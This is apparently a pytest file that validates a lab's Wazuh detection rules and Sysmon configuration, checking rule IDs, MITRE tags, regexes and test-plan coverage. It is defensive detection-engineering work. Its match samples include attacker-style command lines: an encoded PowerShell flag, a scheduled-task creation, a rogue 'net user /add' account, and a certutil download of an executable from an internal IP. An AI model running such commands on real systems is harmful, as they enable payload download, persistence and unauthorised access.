"""Static checks on the lab configuration, so mistakes are caught before they reach the lab."""

import re
import xml.etree.ElementTree as ET  # noqa: S405 - parses only files from this repository
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
RULES = ROOT / "configs" / "wazuh" / "local_rules.xml"
SYSMON = ROOT / "configs" / "sysmon" / "sysmonconfig.xml"
AGENT = ROOT / "configs" / "wazuh" / "agent-ossec-snippet.xml"
TEST_PLAN = ROOT / "docs" / "TEST-PLAN.md"
ATTACK_ID = re.compile(r"^T\d{4}(\.\d{3})?$")


def rules() -> list[ET.Element]:
    return ET.parse(RULES).getroot().findall(".//rule")  # noqa: S314


@pytest.mark.parametrize("path", [RULES, SYSMON, AGENT])
def test_xml_is_well_formed(path: Path) -> None:
    ET.parse(path)  # noqa: S314


def test_rule_ids_are_unique_and_in_the_lab_range() -> None:
    ids = [int(rule.get("id", "0")) for rule in rules()]
    assert ids, "no rules found"
    assert len(ids) == len(set(ids))
    assert all(100100 <= i <= 100199 for i in ids)


def test_every_rule_is_complete() -> None:
    for rule in rules():
        rid = rule.get("id")
        assert 1 <= int(rule.get("level", "0")) <= 16, rid
        assert (rule.findtext("description") or "").startswith("Lab: "), rid
        assert rule.findtext("if_group"), rid
        mitre = [e.text for e in rule.findall("mitre/id")]
        assert mitre and all(ATTACK_ID.match(m or "") for m in mitre), rid
        assert rule.findall("field"), rid


def test_rule_regexes_compile() -> None:
    for rule in rules():
        for field in rule.findall("field"):
            if field.get("type") == "pcre2":
                re.compile(field.text or "")


def test_every_rule_is_in_the_test_plan() -> None:
    plan = TEST_PLAN.read_text(encoding="utf-8")
    for rule in rules():
        assert f"| {rule.get('id')} |" in plan, f"rule {rule.get('id')} has no row in TEST-PLAN.md"


def test_sysmon_config_collects_what_the_rules_need() -> None:
    root = ET.parse(SYSMON).getroot()  # noqa: S314
    groups = {g.get("name") for g in root.iter("RuleGroup")}
    assert {"ProcessCreate", "ProcessAccess", "RegistryEvent"} <= groups
    assert any((e.text or "").endswith("lsass.exe") for e in root.iter("TargetImage"))
    assert any("CurrentVersion\\Run" in (e.text or "") for e in root.iter("TargetObject"))


def test_agent_snippet_forwards_sysmon() -> None:
    root = ET.parse(AGENT).getroot()  # noqa: S314
    locations = {lf.findtext("location") for lf in root.iter("localfile")}
    assert "Microsoft-Windows-Sysmon/Operational" in locations
    assert all(lf.findtext("log_format") == "eventchannel" for lf in root.iter("localfile"))


@pytest.mark.parametrize(
    ("rule_id", "command_line", "should_match"),
    [
        ("100100", " -enc SQBFAFgA ", True),
        ("100100", " -EncodedCommand SQBFAFgA ", True),
        ("100100", " -File script.ps1 ", False),
        ("100103", "schtasks.exe /create /tn x /tr calc.exe ", True),
        ("100103", "schtasks.exe /query ", False),
        ("100104", "net.exe user atomic Passw0rd! /add", True),
        ("100104", "net.exe user atomic", False),
        ("100105", "certutil.exe -urlcache -split -f http://10.0.0.5/a.exe a.exe", True),
        ("100105", "certutil.exe -hashfile a.exe SHA256", False),
    ],
)
def test_command_line_patterns(rule_id: str, command_line: str, should_match: bool) -> None:
    """Python's re supports the PCRE2 syntax used here, so it is a fair stand-in for Wazuh's matcher."""
    [rule] = [r for r in rules() if r.get("id") == rule_id]
    [pattern] = [f.text for f in rule.findall("field") if f.get("name") == "win.eventdata.commandLine"]
    assert bool(re.search(pattern or "", command_line)) is should_match
